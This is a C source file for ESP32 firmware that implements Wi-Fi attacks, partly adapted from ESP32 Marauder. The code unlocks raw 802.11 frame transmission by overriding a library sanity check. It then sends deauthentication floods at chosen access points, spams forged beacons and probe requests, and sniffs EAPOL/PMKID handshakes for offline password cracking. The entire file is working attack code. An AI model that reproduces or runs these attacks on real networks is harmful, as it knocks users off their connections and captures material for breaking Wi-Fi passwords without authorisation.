#include "wifi_attack.h"
#include "board_pins.h"
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include "esp_random.h"
#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>
#include <stdio.h>

static const char* TAG = "wifi_attack";

/*
 * Raw-frame TX unlock. The Wi-Fi lib ships this as a weak symbol that rejects
 * hand-built management frames; defining it here (returning success) lets
 * esp_wifi_80211_tx() send our frames. Adapted from ESP32 Marauder (MIT).
 */
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    (void)arg; (void)arg2; (void)arg3;
    return 0;
}

typedef struct { uint8_t channel; uint8_t bssid[6]; } atk_target_t;

static atk_target_t s_targets[ATK_MAX_TARGETS];
static volatile uint8_t s_ntargets = 0;
static volatile rf_attack_type_t s_type = 0; /* 0 = idle */
static volatile bool s_run = false;
static TaskHandle_t s_task = NULL;
static atk_event_cb_t s_cb = NULL;
static bool s_inited = false;

/* ---- Frame templates (deauth/probe adapted from ESP32 Marauder, MIT) ---- */
static uint8_t s_deauth[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  /* dst (broadcast) */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  /* src = BSSID */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  /* BSSID */
    0xf0, 0xff, 0x02, 0x00               /* seq + reason=2 */
};

static uint8_t s_probe[128] = {
    0x40, 0x00, 0x00, 0x00,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  /* dst */
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06,  /* src (randomized) */
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  /* bssid */
    0x01, 0x00,                          /* seq */
    0x00,                                /* SSID tag */
    0x00                                 /* SSID len (set at runtime) */
};
static const uint8_t s_probe_tail[40] = {
    0x00, 0x00, 0x01, 0x08, 0x8c, 0x12, 0x18, 0x24, 0x30, 0x48, 0x60, 0x6c,
    0x2d, 0x1a, 0xad, 0x01, 0x17, 0xff, 0xff, 0x00, 0x00, 0x7e, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00
};

/* Standard beacon scaffold; SSID + DS(channel) filled at runtime. */
static const char* k_rickroll[8] = {
    "01 Never gonna give you up", "02 Never gonna let you down",
    "03 Never gonna run around",  "04 and desert you",
    "05 Never gonna make you cry","06 Never gonna say goodbye",
    "07 Never gonna tell a lie",  "08 and hurt you"
};
static const char* k_funny[12] = {
    "Abraham Linksys", "Benjamin FrankLAN", "Dora the Internet Explorer",
    "FBI Surveillance Van 4", "Get Off My LAN", "Loading...",
    "Martin Router King", "404 Wi-Fi Unavailable", "Test Wi-Fi Please Ignore",
    "This LAN is My LAN", "Titanic Syncing", "Winternet is Coming"
};

static void rand_mac(uint8_t* m) {
    for (int i = 0; i < 6; i++) m[i] = (uint8_t)(esp_random() & 0xFF);
    m[0] = (m[0] & 0xFE) | 0x02; /* locally-administered unicast */
}

static void set_channel(uint8_t ch) {
    if (ch < 1 || ch > 14) ch = 1;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

/* Build an 802.11 beacon for 'ssid' on 'channel' from random src/bssid. */
static int build_beacon(uint8_t* buf, const char* ssid, uint8_t channel) {
    uint8_t slen = (uint8_t)strlen(ssid);
    if (slen > 32) slen = 32;
    uint8_t mac[6]; rand_mac(mac);
    int n = 0;
    const uint8_t hdr[] = { 0x80, 0x00, 0x00, 0x00,
        0xff,0xff,0xff,0xff,0xff,0xff };            /* dst broadcast */
    memcpy(buf + n, hdr, sizeof(hdr)); n += sizeof(hdr);
    memcpy(buf + n, mac, 6); n += 6;                /* src */
    memcpy(buf + n, mac, 6); n += 6;                /* bssid */
    buf[n++] = 0x00; buf[n++] = 0x00;               /* seq */
    /* timestamp(8) */ for (int i = 0; i < 8; i++) buf[n++] = 0x00;
    buf[n++] = 0x64; buf[n++] = 0x00;               /* beacon interval */
    buf[n++] = 0x01; buf[n++] = 0x04;               /* cap info */
    buf[n++] = 0x00; buf[n++] = slen;               /* SSID tag */
    memcpy(buf + n, ssid, slen); n += slen;
    /* supported rates */
    const uint8_t rates[] = { 0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c };
    memcpy(buf + n, rates, sizeof(rates)); n += sizeof(rates);
    /* DS param (current channel) */
    buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = channel;
    return n;
}

static void emit(const char* s) { if (s_cb) s_cb(s); }

/* ---- EAPOL/PMKID passive capture ---- */
static void eapol_sniff_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
    const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
    const uint8_t* pl = p->payload;
    int len = p->rx_ctrl.sig_len;
    if (len < 40) return;
    /* QoS data (0x88) or data (0x08); LLC/SNAP EAPOL ethertype 0x888e */
    for (int off = 32; off + 2 <= len && off < 64; off++) {
        if (pl[off] == 0x88 && pl[off + 1] == 0x8e) {
            char line[160];
            int m = snprintf(line, sizeof(line), "[EAPOL] ch%u %02X:%02X:%02X:%02X:%02X:%02X",
                             (unsigned)p->rx_ctrl.channel,
                             pl[10], pl[11], pl[12], pl[13], pl[14], pl[15]);
            (void)m;
            emit(line);
            return;
        }
    }
}

static void attack_task(void* arg) {
    (void)arg;
    uint8_t beacon[256];
    uint32_t cycle = 0;
    const uint8_t spam_channels[3] = { 1, 6, 11 };

    while (s_run) {
        rf_attack_type_t t = s_type;
        if (t == ATK_DEAUTH) {
            uint8_t n = s_ntargets;
            if (n == 0) { vTaskDelay(pdMS_TO_TICKS(200)); continue; }
            for (uint8_t i = 0; i < n && s_run; i++) {
                set_channel(s_targets[i].channel);
                vTaskDelay(pdMS_TO_TICKS(1));
                memcpy(&s_deauth[10], s_targets[i].bssid, 6); /* src = BSSID */
                memcpy(&s_deauth[16], s_targets[i].bssid, 6); /* BSSID */
                for (int k = 0; k < 3; k++) esp_wifi_80211_tx(WIFI_IF_AP, s_deauth, sizeof(s_deauth), false);
            }
            vTaskDelay(pdMS_TO_TICKS(20));
        } else if (t == ATK_BEACON_RANDOM || t == ATK_BEACON_RICKROLL || t == ATK_BEACON_FUNNY) {
            char ssid[33];
            const char* name;
            if (t == ATK_BEACON_RICKROLL)      name = k_rickroll[cycle % 8];
            else if (t == ATK_BEACON_FUNNY)    name = k_funny[cycle % 12];
            else { snprintf(ssid, sizeof(ssid), "net_%06lX", (unsigned long)(esp_random() & 0xFFFFFF)); name = ssid; }
            uint8_t ch = spam_channels[cycle % 3];
            set_channel(ch);
            int blen = build_beacon(beacon, name, ch);
            for (int k = 0; k < 3; k++) esp_wifi_80211_tx(WIFI_IF_AP, beacon, blen, false);
            cycle++;
            vTaskDelay(pdMS_TO_TICKS(5));
        } else if (t == ATK_PROBE_FLOOD) {
            const char* name = k_funny[cycle % 12];
            uint8_t slen = (uint8_t)strlen(name);
            if (slen > 32) slen = 32;
            rand_mac(&s_probe[10]);
            s_probe[25] = slen;
            memcpy(&s_probe[26], name, slen);
            uint8_t frame[128 + 40];
            int n = 26 + slen;
            memcpy(frame, s_probe, n);
            memcpy(frame + n, s_probe_tail, sizeof(s_probe_tail));
            n += sizeof(s_probe_tail);
            uint8_t ch = spam_channels[cycle % 3];
            set_channel(ch);
            for (int k = 0; k < 3; k++) esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
            cycle++;
            vTaskDelay(pdMS_TO_TICKS(5));
        } else if (t == ATK_PMKID_HARVEST) {
            /* passive: channel-hop while promiscuous cb captures EAPOL */
            set_channel(spam_channels[cycle % 3]);
            cycle++;
            vTaskDelay(pdMS_TO_TICKS(400));
        } else {
            vTaskDelay(pdMS_TO_TICKS(100));
        }
    }
    s_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t wifi_attack_init(atk_event_cb_t cb) {
    s_cb = cb;
    s_inited = true;
    return ESP_OK;
}

void wifi_attack_clear_targets(void) { s_ntargets = 0; }

bool wifi_attack_add_target(uint8_t channel, const uint8_t bssid[6]) {
    if (s_ntargets >= ATK_MAX_TARGETS) return false;
    s_targets[s_ntargets].channel = channel;
    memcpy(s_targets[s_ntargets].bssid, bssid, 6);
    s_ntargets++;
    return true;
}

uint8_t wifi_attack_target_count(void) { return s_ntargets; }
bool wifi_attack_active(void) { return s_run; }

esp_err_t wifi_attack_start(rf_attack_type_t type, uint8_t param) {
    (void)param;
    if (!s_inited) return ESP_ERR_INVALID_STATE;
    if (s_run) wifi_attack_stop();

    /* We need the AP interface to transmit raw frames. Put Wi-Fi in APSTA with a
     * hidden, closed AP so WIFI_IF_AP is usable, and (for PMKID) promiscuous. */
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    wifi_config_t ap = {0};
    strcpy((char*)ap.ap.ssid, "n");
    ap.ap.ssid_len = 1;
    ap.ap.channel = 1;
    ap.ap.ssid_hidden = 1;
    ap.ap.max_connection = 1; /* some IDF builds reject 0 */
    ap.ap.authmode = WIFI_AUTH_OPEN;
    esp_wifi_set_config(WIFI_IF_AP, &ap);

    if (type == ATK_PMKID_HARVEST) {
        wifi_promiscuous_filter_t filt = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
        esp_wifi_set_promiscuous_filter(&filt);
        esp_wifi_set_promiscuous_rx_cb(eapol_sniff_cb);
        esp_wifi_set_promiscuous(true);
    }

    s_type = type;
    s_run = true;
    if (xTaskCreate(attack_task, "wifi_attack", 4096, NULL, 4, &s_task) != pdPASS) {
        s_run = false;
        s_type = 0;
        return ESP_FAIL;
    }
    ESP_LOGW(TAG, "attack started type=%d targets=%u", (int)type, (unsigned)s_ntargets);
    return ESP_OK;
}

void wifi_attack_stop(void) {
    if (!s_run) return;
    s_run = false;
    s_type = 0;
    /* wait for task to exit */
    for (int i = 0; i < 50 && s_task != NULL; i++) vTaskDelay(pdMS_TO_TICKS(10));
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_mode(WIFI_MODE_STA); /* restore passive-survey mode */
    ESP_LOGW(TAG, "attack stopped");
}
